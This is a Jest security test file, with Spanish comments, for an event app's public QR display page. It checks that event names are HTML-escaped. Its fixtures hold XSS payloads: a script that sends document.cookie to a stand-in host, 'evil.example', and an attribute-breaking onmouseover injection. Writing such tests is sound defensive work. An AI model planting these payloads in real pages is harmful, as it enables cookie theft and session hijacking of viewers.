// La pantalla pública con el QR gigante (`/display/:code`, pensada para
// mostrarse en una TV/tablet del local) incrusta el nombre del evento —
// que puso el DJ — directo en el HTML. Si ese nombre no se escapa, un DJ
// (o cualquiera que sepa el código de un evento ajeno) podría guardar un
// evento con un nombre tipo "<script>…</script>" y ejecutar JS arbitrario
// en la pantalla de cualquiera que abra ese link.
jest.mock('../../src/models/event.model', () => ({
  buscarPorCodigo: jest.fn(),
}));

const eventModel = require('../../src/models/event.model');
const { paginaDisplay } = require('../../src/controllers/display.controller');

function mockRes() {
  const res = {};
  res.status = jest.fn().mockReturnValue(res);
  res.set = jest.fn().mockReturnValue(res);
  res.send = jest.fn().mockReturnValue(res);
  return res;
}

describe('Seguridad: XSS en la página pública de display', () => {
  test('un nombre de evento con <script> llega escapado, nunca como HTML ejecutable', async () => {
    eventModel.buscarPorCodigo.mockResolvedValue({
      id: 'e1',
      code: 'ABC123',
      nombre: '<script>fetch("https://evil.example/robar?c="+document.cookie)</script>',
      status: 'ACTIVO',
    });
    const req = { params: { code: 'abc123' } };
    const res = mockRes();

    await paginaDisplay(req, res);

    const htmlEnviado = res.send.mock.calls[0][0];
    expect(htmlEnviado).not.toContain('<script>fetch');
    expect(htmlEnviado).toContain('&lt;script&gt;');
  });

  test('comillas en el nombre del evento no pueden cerrar un atributo HTML', async () => {
    eventModel.buscarPorCodigo.mockResolvedValue({
      id: 'e1',
      code: 'ABC123',
      nombre: `Fiesta" onmouseover="alert(1)`,
      status: 'ACTIVO',
    });
    const req = { params: { code: 'abc123' } };
    const res = mockRes();

    await paginaDisplay(req, res);

    const htmlEnviado = res.send.mock.calls[0][0];
    expect(htmlEnviado).not.toContain('" onmouseover="alert(1)');
    expect(htmlEnviado).toContain('&quot; onmouseover=');
  });
});
